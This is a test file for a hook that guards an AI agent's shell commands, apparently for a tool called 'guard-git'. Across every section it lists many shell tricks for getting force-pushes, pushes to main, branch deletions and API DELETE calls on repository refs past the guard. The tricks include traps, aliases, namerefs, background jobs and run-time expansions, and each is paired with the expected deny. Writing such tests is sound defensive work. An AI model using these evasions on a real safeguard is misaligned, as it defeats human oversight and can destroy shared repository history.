    ['mkdir -p a; for d in a; do cd $d; printf "git push --force origin x\\n" > s.sh; cd ..; done; bash a/s.sh', /written earlier in the same command line/],
    ["for d in a b; do cd $d; echo x > s.sh; cd ..; done; bash b/s.sh", /written earlier in the same command line/],
    ["for d in a b; do pushd $d; echo 'git push -f origin x' > s.sh; popd; done; sh a/s.sh", /written earlier in the same command line/],
    ["while [ -f x ]; do cd a; echo x > run.sh; done; bash ./a/a/run.sh", /written earlier in the same command line/],
  ])("denies %s in well under 2 s (a loop that cd's into relative directories and writes files)", (command, reason) => {
    const { reason: got, ms } = timedDecision(command);
    expect(got).toMatch(reason);
    expect(ms).toBeLessThan(2000);
  });

  it.each([
    "for d in a b; do cd $d && npm run build > build.log; cd ..; done",
    "for d in a b; do pushd $d; npm test > t.log; popd; done",
    "for d in a b; do (cd $d && npm test > t.log); done",
    "for d in a b; do cd $d; for f in x y; do echo $f >> out.txt; done; cd ..; done",
  ])("allows %s in well under 2 s", (command) => {
    const { reason, ms } = timedDecision(command);
    expect(reason).toBeNull();
    expect(ms).toBeLessThan(2000);
  });

  it("denies (fails closed) a command line that needs more analysis than the step budget allows", () => {
    const { reason, ms } = timedDecision("true; ".repeat(250000));
    expect(reason).toMatch(/needs too much analysis to be checked within the hook's time limit/);
    expect(ms).toBeLessThan(8000);
  });

  it("denies (fails closed) when the evaluation time budget is spent", () => {
    const heavy = "for a in 1 2; do for b in 1 2; do " + "X=$a$b; ".repeat(3000) + "done; done";
    expect(timedDecision(heavy).reason).toBeNull();
    expect(timedDecision(heavy, { env: { NEXORA_GUARD_BUDGET_MS: "1" } }).reason).toMatch(/needs too much analysis/);
  });

  it("denies (fails closed) when the watchdog fires before the check has decided", () => {
    // NEXORA_GUARD_FAST_MS=0: no in-thread stage, the worker decides under the watchdog.
    const { reason, ms } = timedDecision("git status", { env: { NEXORA_GUARD_WATCHDOG_MS: "1", NEXORA_GUARD_FAST_MS: "0" } });
    expect(reason).toMatch(/could not be checked within the hook's time limit/);
    expect(ms).toBeLessThan(2000);
  });

  it("decides an ordinary command in the hook's own thread, without the worker (the watchdog is not involved)", () => {
    expect(timedDecision("git status", { env: { NEXORA_GUARD_WATCHDOG_MS: "1" } }).reason).toBeNull();
    expect(timedDecision("git push --force origin x", { env: { NEXORA_GUARD_WATCHDOG_MS: "1" } }).reason).toMatch(/force-push/);
  });

  it("hands a command its own thread cannot decide in time to the worker, which decides it from scratch", () => {
    const heavy = "for a in 1 2; do for b in 1 2; do " + "X=$a$b; ".repeat(3000) + "done; done";
    expect(fastDecision(heavy, repoOn("claude/feature"), { fastMs: 1 })).toBeNull();
    expect(timedDecision(heavy, { env: { NEXORA_GUARD_FAST_MS: "1" } }).reason).toBeNull();
    expect(timedDecision(`${heavy}; git push --force origin x`, { env: { NEXORA_GUARD_FAST_MS: "1" } }).reason).toMatch(/force-push/);
    // ... and the watchdog still bounds the worker
    expect(timedDecision(heavy, { env: { NEXORA_GUARD_FAST_MS: "1", NEXORA_GUARD_WATCHDOG_MS: "1" } }).reason).toMatch(
      /could not be checked within the hook's time limit/,
    );
  });

  it("keeps the step and time budgets in the in-thread stage (a deny there is final)", () => {
    const cwd = repoOn("claude/feature");
    const heavy = "for a in 1 2; do for b in 1 2; do " + "X=$a$b; ".repeat(3000) + "done; done";
    expect(fastDecision(heavy, cwd, { budgetMs: 1 })?.reason).toMatch(/needs too much analysis/);
    // The step budget denies in this thread, or (on a slow machine) the stage hands it on and the worker denies.
    const steps = fastDecision("true; ".repeat(250000), cwd);
    if (steps !== null) expect(steps.reason).toMatch(/needs too much analysis/);
  });

  it.each([
    {
      name: "a loop that never yields",
      fn: () => {
        for (;;) {
          // spin
        }
      },
    },
    // Polynomial backtracking (about n^6 steps: 80 characters take about 1 s, 400 would take hours) keeps the run
    // inside the regular-expression engine without an exponential pattern; the input is a fixed test string.
    { name: "a backtracking regular expression", fn: () => /^a*a*a*a*a*a*b$/.test("a".repeat(400)) },
  ])("the in-thread stage's hard time limit stops $name", ({ fn }) => {
    const start = Date.now();
    expect(withHardLimit(fn, 50)).toEqual({ done: false });
    expect(Date.now() - start).toBeLessThan(1000);
    expect(withHardLimit(() => 42, 50)).toEqual({ done: true, value: 42 });
  });

  it.each([
    // quadratic scans found while bounding the evaluation: each used to take 6-15 s
    { name: "a long array-subscript text", command: "x='" + "[".repeat(200000) + "'; (( x ))" },
    { name: "a command with many words", command: "git push origin " + "x ".repeat(40000) },
  ])("decides $name in well under 2 s", ({ command }) => {
    const { reason, ms } = timedDecision(command);
    expect(reason).toBeNull();
    expect(ms).toBeLessThan(2000);
  });
});

describe("guard-git: unset and loop variables in conditional, pipeline and function context (verifier round 3, finding 1)", () => {
  it.each([
    "F=--force; test -e nofile && unset F; git push $F origin claude/feature",
    "B=main; f() { unset B; }; git push origin $B",
    "B=main; false && for B in claude/x; do :; done; git push origin $B",
    "B=main; unset -f B; git push origin $B",
    "B=main; unset -fv B; git push origin $B",
    "B=main; echo | for B in feature; do :; done; git push origin $B",
    "B=main; unset B | cat; git push origin $B",
    "B=main; { unset B; } & git push origin $B",
    "B=main; [ -f x ] || unset -v B; git push origin $B",
    "B=main; for i in 1; do [ -f x ] && unset B; done; git push origin $B",
    "B=main; f() { local B; unset B; }; f; git push origin $B",
    "B=main; true && for B in claude/x; do :; done; git push origin $B",
    // a name computed at run time may unset any variable: ${R:-main} may then be main
    "R=claude/x; unset $X; git push origin ${R:-main}",
    // a function body does not change the state where it is defined, but a command name computed at run
    // time may call any function defined so far
    'f() { git checkout main; }; F=$(echo f); "$F"; git push',
    'f() { git checkout main; }; F=$(echo f); command "$F"; git push',
    'f() { git push origin HEAD; }; git checkout main; F=$(echo f); "$F"',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "B=main; unset B; git push origin $B",
    "B=claude/x; unset B; B=claude/y; git push origin \"$B\"",
    "for B in claude/x; do :; done; git push origin $B",
    "f() { cd a; git checkout main; }; git push origin HEAD",
    'f() { echo hi; }; X=$(command -v npm); "$X" test',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: trap actions are checked where they run (verifier round 3, finding 2)", () => {
  it.each([
    "trap 'git push origin HEAD' EXIT; git checkout main",
    "f() { git push origin HEAD; }; trap f EXIT; git checkout main",
    "trap 'git push origin HEAD' ERR; git checkout main; false",
    "trap 'git push origin HEAD' RETURN; f() { git checkout main; }; f",
    "trap 'git push origin HEAD' 0; git checkout main",
    "trap -- 'git push origin HEAD' EXIT; git checkout main",
    // set -e or a signal can end the shell between the two checkouts
    "trap \"git push origin HEAD\" EXIT; git checkout main && git checkout claude/feature",
    "trap 'git push origin HEAD' EXIT; for b in main; do git checkout $b; done",
    "( trap 'git push origin HEAD' EXIT; git checkout main )",
    "bash -c \"trap 'git push origin HEAD' EXIT; git checkout main\"",
    // a later definition does not remove the body the trap may call
    "f() { git push origin HEAD; }; trap f EXIT; f() { :; }; git checkout main",
    // DEBUG runs before every later command: its checkout applies to them
    "trap 'git checkout main' DEBUG; git push",
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out|can push to main|cannot determine the branch/);
  });

  it.each([
    "trap 'rm -f /tmp/x' EXIT; git push -u origin claude/x",
    "trap 'rm -rf \"$tmp\"' EXIT; tmp=$(mktemp -d); git push -u origin claude/x",
    "trap 'git push origin HEAD' EXIT; git status",
    "f() { echo hi; }; trap f EXIT; git push origin HEAD",
    "cleanup() { rm -f /tmp/x; }; trap cleanup EXIT; for i in 1 2 3; do gh pr checks 1 && break; sleep 5; done",
  ])("allows %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: gh api grouped short flags are expanded like pflag (verifier round 3, finding 3)", () => {
  it.each([
    "gh api -iH 'Accept: x' -X DELETE repos/o/r",
    "gh api -iX DELETE repos/o/r",
    "gh api -iXDELETE repos/o/r",
    "gh api -iX=DELETE repos/o/r",
    "gh api -i -iiX DELETE repos/o/r",
    "gh api -iF force=true -X PATCH repos/o/r/git/refs/heads/x -f sha=abc",
    "gh api -iF=force=true -X PATCH repos/o/r/git/refs/heads/x",
    "gh api -iq .x -X DELETE repos/o/r/git/refs/heads/feature",
    "gh api -ip x -X DELETE repos/o/r",
    "gh api -iX PUT repos/o/r/pulls/1/merge",
    // a group or an argument computed at run time may be -X DELETE
    "gh api -i$X repos/o/r",
    "gh api $X repos/o/r",
    "gh api -H $H repos/o/r",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "gh api -i repos/o/r/pulls/1",
    "gh api -iH 'Accept: x' repos/o/r/pulls/1",
    "gh api -iq .x repos/o/r/pulls/1",
    "gh api -iXPOST repos/o/r/issues/1/comments -fbody=x",
    'gh api "$EP"',
    'gh api "$EP" --jq .x',
    'gh api -H "$H" repos/o/r/pulls/1',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: cd follows HOME and CDPATH as the command line sets them (verifier round 3, finding 4)", () => {
  let root = "";
  let feature = "";
  beforeAll(() => {
    root = mkdtempSync(join(tmpdir(), "nexora-guard-cdpath-"));
    feature = join(root, "F");
    initRepo(feature, "claude/feature");
    initRepo(join(feature, "sub"), "claude/feature");
    initRepo(join(root, "O", "sub"), "main");
    initRepo(join(root, "M"), "main");
  });
  afterAll(() => rmSync(root, { recursive: true, force: true }));

  /** Runs the hook from the feature repository with HOME set to it and CDPATH as given. */
  function decideFrom(command: string, env: Record<string, string> = {}): string | null {
    const input = JSON.stringify({ tool_name: "Bash", tool_input: { command: command.replaceAll("{ROOT}", root) }, cwd: feature });
    const base: Record<string, string | undefined> = { ...process.env, HOME: feature };
    delete base.CDPATH;
    const result = spawnSync(process.execPath, [HOOK], { input, encoding: "utf8", env: { ...base, ...env } });
    expect(result.status).toBe(0);
    if (!result.stdout.trim()) return null;
    const out = JSON.parse(result.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } };
    expect(out.hookSpecificOutput.permissionDecision).toBe("deny");
    return out.hookSpecificOutput.permissionDecisionReason;
  }

  it.each([
    "CDPATH={ROOT}/O cd sub && git push origin HEAD",
    "export CDPATH={ROOT}/O; cd sub && git push",
    "CDPATH={ROOT}/O; cd sub && git push",
    "HOME={ROOT}/M; cd && git push origin HEAD",
    "HOME={ROOT}/M; cd ~ && git push",
    "HOME={ROOT}/M cd && git push",
    "HOME=$X; cd && git push",
    // HOME comes from the environment, so it stays exported when reassigned
    "HOME={ROOT}/M; bash -c 'cd && git push'",
    "pushd && git push",
  ])("denies %s (bash lands in a repository on main, or one the guard cannot determine)", (command) => {
    expect(decideFrom(command)).toMatch(/main is checked out|cannot determine the branch/);
  });

  it("denies a relative cd when CDPATH comes from the environment", () => {
    expect(decideFrom("cd sub && git push", { CDPATH: join(root, "O") })).toMatch(/cannot determine the branch/);
  });

  it.each([
    ["cd sub && git push", {}],
    ["cd ./sub && git push", { CDPATH: "{ROOT}/O" }],
    ["CDPATH=; cd sub && git push", { CDPATH: "{ROOT}/O" }],
    ["cd && git push origin HEAD", {}],
    ["cd ~ && git push", {}],
    ["cd ~/sub && git push", {}],
  ] as const)("allows %s", (command, env) => {
    const filled = Object.fromEntries(Object.entries(env).map(([k, v]) => [k, v.replaceAll("{ROOT}", root)]));
    expect(decideFrom(command, filled)).toBeNull();
  });
});

describe("guard-git: unset, readonly, namerefs, wrappers and run-time command names (verifier round 4)", () => {
  it.each([
    // finding 1: an operand that is not a variable name is an error that unsets nothing
    "F=--force; unset F=x; git push $F origin claude/feature",
    "F=--force; unset 'F x'; git push $F origin claude/feature",
    "F=--force; unset F.x; git push $F origin claude/feature",
    "F=--force; unset F+; git push $F origin claude/feature",
    "F=--force; unset -- F/; git push $F origin claude/feature",
    "F=--force; unset -v F=; git push $F origin claude/feature",
    "B=main; unset B=1; git push origin $B",
    "F=--force; exec 3>&1; command unset F=x; git push $F origin claude/feature",
    // finding 2: bash runs command_not_found_handle by itself for any command it cannot find
    "command_not_found_handle() { git checkout main; }; nonexistentcmd_xyz; git push origin HEAD",
    "command_not_found_handle() { git checkout main; }; xyz; git push",
    "command_not_found_handle() { git push origin HEAD; }; git checkout main; xyz",
    "function command_not_found_handle { git checkout main; }; xyz; git push",
    "bash -c 'command_not_found_handle() { git checkout main; }; xyz; git push'",
    // a function passed to a shell in the environment
    "env 'BASH_FUNC_f%%=() { git checkout main; }' bash -c 'f; git push origin HEAD'",
    // finding 3: a readonly variable, coproc, a program that cannot run a builtin, select at end of input
    "readonly F=--force; unset F; git push $F origin claude/feature",
    "declare -r B=main; unset B; git push origin $B",
    "B=main; readonly B; unset B; git push origin $B",
    "readonly B=main; for B in claude/x; do :; done; git push origin $B",
    "F=--force; coproc unset F; git push $F origin claude/feature",
    "F=--force; env unset F; git push $F origin claude/feature",
    "F=--force; nohup unset F; git push $F origin claude/feature",
    "F=--force; sudo unset F; git push $F origin claude/feature",
    "F=--force; xargs unset F < /dev/null; git push $F origin claude/feature",
    "git checkout main; nice export B=claude/x; git push origin $B",
    "B=main; select B in x; do break; done < /dev/null; git push origin $B",
    // finding 4: namerefs (declare/typeset/local -n), also through a run-time option or operand
    "declare -n r=B; B=main; git push origin $r",
    'declare -n r=B; B=main; git push origin "$r"',
    "B=main; declare -n r=B; git push origin $r",
    "F=--force; declare -n r=F; git push $r origin claude/feature",
    "typeset -n r=B; B=main; git push origin $r",
    'f() { git checkout main; }; declare -n r=x; x=f; "$r"; git push origin HEAD',
    "f() { local -n r=B; B=main; git push origin $r; }; f",
    "O=$(echo -n); declare $O r=B; B=main; git push origin $r",
    "B=claude/x; V=$(echo B=main); declare $V; git push origin $B",
    // finding 5: a quoted run-time command name may be gh
    'G=$(echo gh); X=$(echo XDELETE); "$G" api -i$X repos/o/r',
    'G=$(echo gh); X=$(echo XDELETE); "$G" api -$X repos/o/r',
    'G=$(echo gh); X=$(echo XDELETE); "$G" api "$X" repos/o/r',
    "X=$(echo XDELETE); gh api -$X repos/o/r",
    // a run-time command name or env operand may be a wrapper or an assignment
    '"$X" git push --force origin x',
    'nohup "$X" git push --force origin x',
    'env "FOO=$x" git push --force origin x',
    "env \"FOO=$x\" bash -c 'git push --force origin x'",
    // GIT_DIR=$x may name a repository with main checked out
    'env "GIT_DIR=$x" git push origin HEAD',
    'sudo "FOO=$x" git push --force origin x',
    "env -$X 'git push --force origin x'",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "F=--force; unset F; git push $F origin claude/feature",
    "F=--force; time unset F; git push $F origin claude/feature",
    "F=--force; command unset F; git push $F origin claude/feature",
    "F=--force; builtin unset F; git push $F origin claude/feature",
    "declare -a list=(a b); unset 'list[0]'; git push origin claude/feature",
    "readonly X=1; git push origin claude/feature",
    "declare -r X=1; echo $X; git push origin claude/feature",
    "f() { local x=$1; echo $x; }; f a; git push origin claude/feature",
    "nonexistentcmd_xyz; git push origin claude/feature",
    'G=$(command -v gh); "$G" api repos/o/r/pulls/1',
    'env "FOO=$x" npm test',
    // env reads options only before the first assignment: "$X" here is the command, not -S
    'env FOO=1 "$X" test',
    '"$EDITOR" notes.txt',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Re-analysis from later words nests (each wrapper after a run-time or unknown command name): it counts
  // against the evaluation budget, so the hook denies quickly instead of waiting for its watchdog.
  // ("$X" nohup "$X" nohup … is denied before that: a quoted run-time name with a run-time argument may be eval.)
  it.each([`"$X" ${"nohup x ".repeat(40)}git status`, `${"foo nohup ".repeat(40)}git status`])(
    "denies a nested wrapper chain within the evaluation budget: %s",
    (command) => {
      const { reason, ms } = timedDecision(command);
      expect(reason).toMatch(/too much analysis/);
      expect(ms).toBeLessThan(5000);
    },
  );
});

describe("guard-git: a trap set in a function body counts from the function's first possible call", () => {
  const SET_EXIT = "f() { trap 'git push origin HEAD' EXIT; }";
  it.each([
    // never called: the body sets no trap (its definition is checked, but does not run)
    `${SET_EXIT}; git checkout main`,
    "function f { trap 'git push origin HEAD' EXIT; }; git checkout main",
    `${SET_EXIT}; g() { f; }; git checkout main`,
    "f() { trap 'git checkout main' DEBUG; }; git push",
    `${SET_EXIT}; git checkout main && git checkout claude/feature && git push origin HEAD`,
  ])("allows %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it.each([
    `${SET_EXIT}; f; git checkout main`,
    `${SET_EXIT}; git checkout main; f`,
    `${SET_EXIT}; git checkout main && f`,
    `${SET_EXIT}; for i in 1 2; do f; done; git checkout main`,
    `${SET_EXIT}; while [ -f x ]; do f; done; git checkout main`,
    `${SET_EXIT}; [ -f x ] && f; git checkout main`,
    `${SET_EXIT}; if [ -f x ]; then f; fi; git checkout main`,
    `${SET_EXIT}; g() { f; }; g; git checkout main`,
    `${SET_EXIT}; g() { h() { f; }; h; }; g; git checkout main`,
    // called from a trap action (trap f INT may run f, which sets the EXIT trap)
    `${SET_EXIT}; trap f INT; git checkout main`,
    // a command name or script only known at run time may call it
    `${SET_EXIT}; F=$(echo f); "$F"; git checkout main`,
    `${SET_EXIT}; eval f; git checkout main`,
    `${SET_EXIT}; (f; git checkout main)`,
    "f() { trap 'git checkout main' DEBUG; }; f; git push",
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out|can push to main|cannot determine the branch/);
  });
});

describe("guard-git: an unquoted run-time expansion splits into words wherever it is in a word", () => {
  it.each([
    // X=' --force' / X=' -XDELETE': the literal prefix goes with the first word, the rest are new words
    "git push origin claude/x$X",
    "git push origin claude/x${X}",
    "git push origin claude/x$(cat f)",
    "git push origin claude/x`cat f`",
    "git push origin a=$X",
    "git push origin claude/${X:-a --force}",
    "X='a --force'; git push origin ${Y:-$X}",
    "git reset HEAD$X",
    "git clean -n$X",
    "git branch claude/x$X",
    "gh api repos/o/r$X",
    "gh api repos/o/r${X}/issues",
    "gh repo sync o/r$X",
    // a known value with run-time parts, and $@ / $* (one word per parameter, whatever IFS is)
    "bash -c 'git push origin claude/$1' _ \"$X\"",
    "bash -c 'git push origin $*' _ a --force",
    // a known value splits at IFS as the line sets it; an IFS only known at run time may split anywhere
    "IFS=:; X='a:--force'; git push origin claude/x$X",
    "IFS=$Z; X='claude/x'; git push origin $X",
    // NAME=value is an assignment only before the command or for a declaration command
    "git -c a=$X push origin claude/x",
    "env A=$X git status",
    // a literal command name with a run-time part is a command line computed at run time
    "git$X push",
    "$(git rev-parse --show-toplevel)/scripts/x.sh",
  ])("denies %s (the run-time value may hold blanks)", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(["git reset *", "git reset HEAD *", "git clean -n -*", "git branch -d -*", "touch -- --hard; git reset ?-hard"])(
    "denies %s (a file-name pattern that may expand to an option such as --hard)",
    (command) => {
      expect(hookDecision(command)).toMatch(/file-name pattern/);
    },
  );

  it.each(["git checkout ?* && git push"])("denies %s (the pattern may expand to several words, -b main among them)", (command) => {
    expect(hookDecision(command)).toMatch(/cannot determine the branch/);
  });

  it.each(["git add src/*.ts", "git reset HEAD src/*.ts", "git checkout -- *.json && git push", "git status *", "ls -*; git push origin claude/x", "[ -f x ] && git push origin claude/x"])(
    "allows %s (a pattern with a literal start, or not in an option position)",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );

  it.each(["git push origin claude/x$X", "git push origin claude/x$(cat f)"])("denies %s with a deny reason that names the run-time argument", (command) => {
    expect(hookDecision(command)).toMatch(/push argument computed at run time .*could be an option such as --force/);
  });

  it.each([
    // the expansion may be no word, several, or options: the branch git leaves checked out is not known
    "git checkout claude/x$X && git push",
    "git checkout main $Y && git push",
    "git checkout main -- $Y && git push",
    "git symbolic-ref $X && git push",
    "git rebase $X && git push",
    "git worktree add ../w$X && git push",
  ])("denies %s (the branch it leaves cannot be determined)", (command) => {
    expect(hookDecision(command)).toMatch(/cannot determine the branch|main is checked out/);
  });

  it.each([
    'git push origin "claude/x$X"',
    'git push -u origin "claude/$TOPIC"',
    'gh api "repos/o/r/pulls/$N"',
    "X=abc; git push origin claude/x$X",
    "X=abc; Y=$X/d; git push origin claude/$Y",
    "X='a b'; git push origin \"claude/$X\"",
    // assignments and declaration commands do not split
    "export A=$X; git push origin claude/x",
    "B=$X git push origin claude/x",
    "f() { local A=$X; }; git push origin claude/x",
    "declare -x A=$X; git push origin claude/x",
    // numbers, $? and ~user have no blanks to split at; nor does a ref name
    "git push origin claude/x$((1+2))",
    "git push origin claude/x$?",
    "git push -u origin claude/$(git branch --show-current)",
    // a redirection target is not split
    "npm test > $LOG_DIR/build.log 2>&1; ./scripts/check.sh",
    "git checkout -- $F",
    "echo $X$Y foo$Z",
    "cd $D/sub && ls",
    'bash -c \'git push origin "claude/$1"\' _ "$X"',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: shell aliases are expanded where a command word names them (verifier round 1, finding 1)", () => {
  it.each([
    // the alias calls a function whose body sets the trap: the trap counts from there
    'shopt -s expand_aliases\nf() { trap "git push origin HEAD" EXIT; }\nalias g=f\ng\ngit checkout main',
    "f() { trap 'git push origin HEAD' EXIT; }; alias g='f'; eval g; git checkout main",
    "alias g=f; f() { trap 'git push origin HEAD' EXIT; }; eval g; git checkout main",
    // the alias sets the trap itself
    "alias g='trap \"git push origin HEAD\" EXIT'; eval g; git checkout main",
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out/);
  });

  it.each([
    // the arguments after the alias go with its value, as bash expands it
    "alias g='git push origin'; eval g --force x",
    "shopt -s expand_aliases\nalias g='git push origin'\ng --force x",
    // a value that ends in a blank makes the next word an alias too
    "shopt -s expand_aliases\nalias s='sudo '\nalias p='git push origin'\ns p --force x",
  ])("denies %s (force push through an alias)", (command) => {
    expect(hookDecision(command)).toMatch(/force-push/);
  });

  it.each([
    "alias ll='ls -la'; ll; git push origin claude/x",
    "alias p='git push origin'; eval p claude/x",
    // defined, never used: the function is not called
    "f() { trap 'git push origin HEAD' EXIT; }; alias g=f; git checkout main",
    // aliases that name each other expand once each
    "alias a=b; alias b=a; eval a; git push origin claude/x",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: a trap set in a process that may outlive the next commands counts after them (verifier round 1, finding 2)", () => {
  const SET_EXIT = "f() { trap 'git push origin HEAD' EXIT; sleep 2; }";
  it.each([
    `${SET_EXIT}; coproc f; git checkout main`,
    `${SET_EXIT}; (f) & git checkout main`,
    `${SET_EXIT}; (f) | cat & git checkout main`,
    `${SET_EXIT}; export -f f; bash -c f & git checkout main`,
    `${SET_EXIT}; echo x > >(f); git checkout main`,
    "(trap 'git push origin HEAD' EXIT; sleep 2) & git checkout main",
    // a background process started by a subshell that has ended may still be running
    "( (trap 'git push origin HEAD' EXIT; sleep 2) & ); git checkout main",
    "f() { (trap 'git push origin HEAD' EXIT; sleep 2) & }; f; git checkout main",
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out|cannot determine the branch|without an explicit branch/);
  });

  it.each([
    // a subshell that is waited for has run its EXIT trap before the checkout
    `${SET_EXIT}; (f); git checkout main`,
    "(trap 'git push origin HEAD' EXIT; git push origin claude/x); git checkout main",
    // never called
    "f() { (trap 'git push origin HEAD' EXIT; sleep 2) & }; git checkout main",
    "(trap 'echo done' EXIT; npm test) & git push origin claude/x; wait",
    // a loop that starts such a process on each pass still reaches its fixed point
    "for i in 1 2 3; do (trap 'rm -f x' EXIT; npm test) & done; wait; git push origin claude/x",
    "for d in a b c d e f g h; do (cd $d; trap 'rm -f x' EXIT; npm test) & done; wait; git push origin claude/x",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: a sourced file or a script may call a function that sets a trap (verifier round 2, finding 1)", () => {
  const SET_EXIT = "f() { trap 'git push origin HEAD' EXIT; }";
  const SET_EXIT_SLOW = "f() { trap 'git push origin HEAD' EXIT; sleep 5; }";
  it.each([
    // a sourced file runs in this shell and may call any function defined so far
    `${SET_EXIT}; source "$S"; git checkout main`,
    `${SET_EXIT}; . ./x.sh; git checkout main`,
    `${SET_EXIT}; source ./x.sh; git checkout main`,
    `${SET_EXIT}; source /nonexistent/y.sh; git checkout main`,
    `${SET_EXIT}; git checkout main; source ./x.sh`,
    // a script run as a new process may call an exported function (its EXIT trap fires when it ends)
    `${SET_EXIT_SLOW}; export -f f; bash ./x.sh & git checkout main`,
    `${SET_EXIT_SLOW}; export -f f; ./x.sh & git checkout main`,
    `${SET_EXIT}; export -f f; git checkout main; bash ./x.sh`,
    `${SET_EXIT}; export -f f; git checkout main; ./x.sh`,
    `${SET_EXIT}; export -f f; git checkout main; nohup ./x.sh`,
    `${SET_EXIT}; export -f f; git checkout main; python3 x.py`,
    `${SET_EXIT}; declare -fx f; git checkout main; ./x.sh`,
    `${SET_EXIT}; typeset -f -x f; git checkout main; ./x.sh`,
    `set -a; ${SET_EXIT}; git checkout main; ./x.sh`,
    `set -o allexport; ${SET_EXIT}; git checkout main; ./x.sh`,
    // a run-time operand of export may be -f and name any function
    `${SET_EXIT}; export $X; git checkout main; ./x.sh`,
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out/);
  });

  it.each([
    // not exported: a script cannot call it
    `${SET_EXIT}; ./x.sh; git checkout main`,
    `${SET_EXIT}; bash ./x.sh; git checkout main`,
    // called, but on a feature branch
    `${SET_EXIT}; source ./x.sh`,
    `${SET_EXIT}; export -f f; ./x.sh`,
    // a function that sources a file is not called again through it
    "load() { source ./env.sh; }; load; git status",
    "f() { echo hi; }; export -f f; for i in 1 2 3; do ./x.sh $i; done; git checkout main",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: a background or pipeline command may run after the commands that follow it (verifier round 2, findings 2-4)", () => {
  const SET_EXIT = "f() { trap 'git push origin HEAD' EXIT; sleep 5; }";
  it.each([
    // a function call or compound command run in the background inside a subshell or nested shell
    `${SET_EXIT}; ( f & ); git checkout main`,
    `${SET_EXIT}; x=$(f > /dev/null &); git checkout main`,
    `${SET_EXIT}; ( { f; } & ); git checkout main`,
    `${SET_EXIT}; ( if :; then f; fi & ); git checkout main`,
    `${SET_EXIT}; ( f | cat & ); git checkout main`,
    `${SET_EXIT}; export -f f; bash -c 'f &'; git checkout main`,
    `${SET_EXIT}; ( f; f & ); git checkout main`,
    // a background compound command that contains a shell or subshell
    `{ bash -c "trap 'git push origin HEAD' EXIT; sleep 5"; } & git checkout main`,
    "{ (trap 'git push origin HEAD' EXIT; sleep 5); } & git checkout main",
    `if true; then bash -c "trap 'git push origin HEAD' EXIT; sleep 5"; fi & git checkout main`,
    `for i in 1; do bash -c "trap 'git push origin HEAD' EXIT; sleep 5"; done & git checkout main`,
    `bash -c "{ trap 'git push origin HEAD' EXIT; sleep 5; } &"; git checkout main`,
    `bash -c "f() { trap 'git push origin HEAD' EXIT; sleep 5; }; f &"; git checkout main`,
    // a plain background command racing a later checkout
    "(sleep 5; git push origin HEAD) & git checkout main",
    "bash -c 'sleep 5; git push origin HEAD' & git checkout main",
    "nohup sh -c 'sleep 5; git push origin HEAD' & git checkout main",
    "{ sleep 5; git push origin HEAD; } & git checkout main",
    "git push origin HEAD & git checkout main",
    // `wait` is not modelled: a background command counts as running until the line ends (over-approximation)
    "git push origin HEAD & wait; git checkout main",
    // `&` puts the whole and-or list in the background
    "git push origin HEAD && sleep 5 & git checkout main",
    "sleep 5 && git push origin HEAD & git checkout main",
    // the commands of a pipeline run at the same time
    "git push origin HEAD | git checkout main",
    "echo <(sleep 5; git push origin HEAD); git checkout main",
    "coproc git push origin HEAD; git checkout main",
  ])("denies %s from a feature-branch session", (command) => {
    expect(hookDecision(command)).toMatch(/main is checked out/);
  });

  it.each([
    `${SET_EXIT.replace("git push origin HEAD", "echo hi")}; ( f & ); git checkout main`,
    "git push origin HEAD & git status",
    "(sleep 1; git push origin HEAD) & git status; wait",
    "npm test & git status",
    "git log | head -5; git checkout main",
    "while read b; do echo $b; done < <(git branch); git status",
    // a loop that starts background commands on each pass reaches its fixed point
    "for i in 1 2 3; do git push origin claude/x & done; wait; git status",
    `for i in 1 2 3; do bash -c "trap 'echo hi' EXIT" & done; ls`,
    "while read x; do ( trap 'echo $x' EXIT; sleep 1 ) & done < f.txt; git status",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // A background command is checked again after later commands only when the state they share has changed.
  it("checks a line with many background commands and branch switches within the time budget", () => {
    const jobs = Array.from({ length: 60 }, (_, i) => `git status ${i} &`).join(" ");
    const switches = Array.from({ length: 100 }, (_, i) => `git checkout -b t${i};`).join(" ");
    const { reason, ms } = timedDecision(`${jobs} ${switches} git push origin claude/x`);
    expect(reason).toBeNull();
    expect(ms).toBeLessThan(3000);
  });
});

describe("guard-git: a gh pr close argument computed at run time may be --delete-branch (verifier round 2, finding 5)", () => {
  it.each(["gh pr close 1$X", "gh pr close 1 $X", "gh pr close $X", 'gh pr close 1 "$X"', "gh pr close 1 --comment $MSG", "gh -R o/r pr close $X"])(
    "denies %s",
    (command) => {
      expect(hookDecision(command)).toMatch(/could be --delete-branch/);
    },
  );

  it.each(["gh pr close 1", 'gh pr close 1 --comment "$MSG"', 'gh pr close 1 -c "$MSG"', 'gh pr close 1 -R "$REPO"', "X=12; gh pr close $X"])(
    "allows %s",
    (command) => {
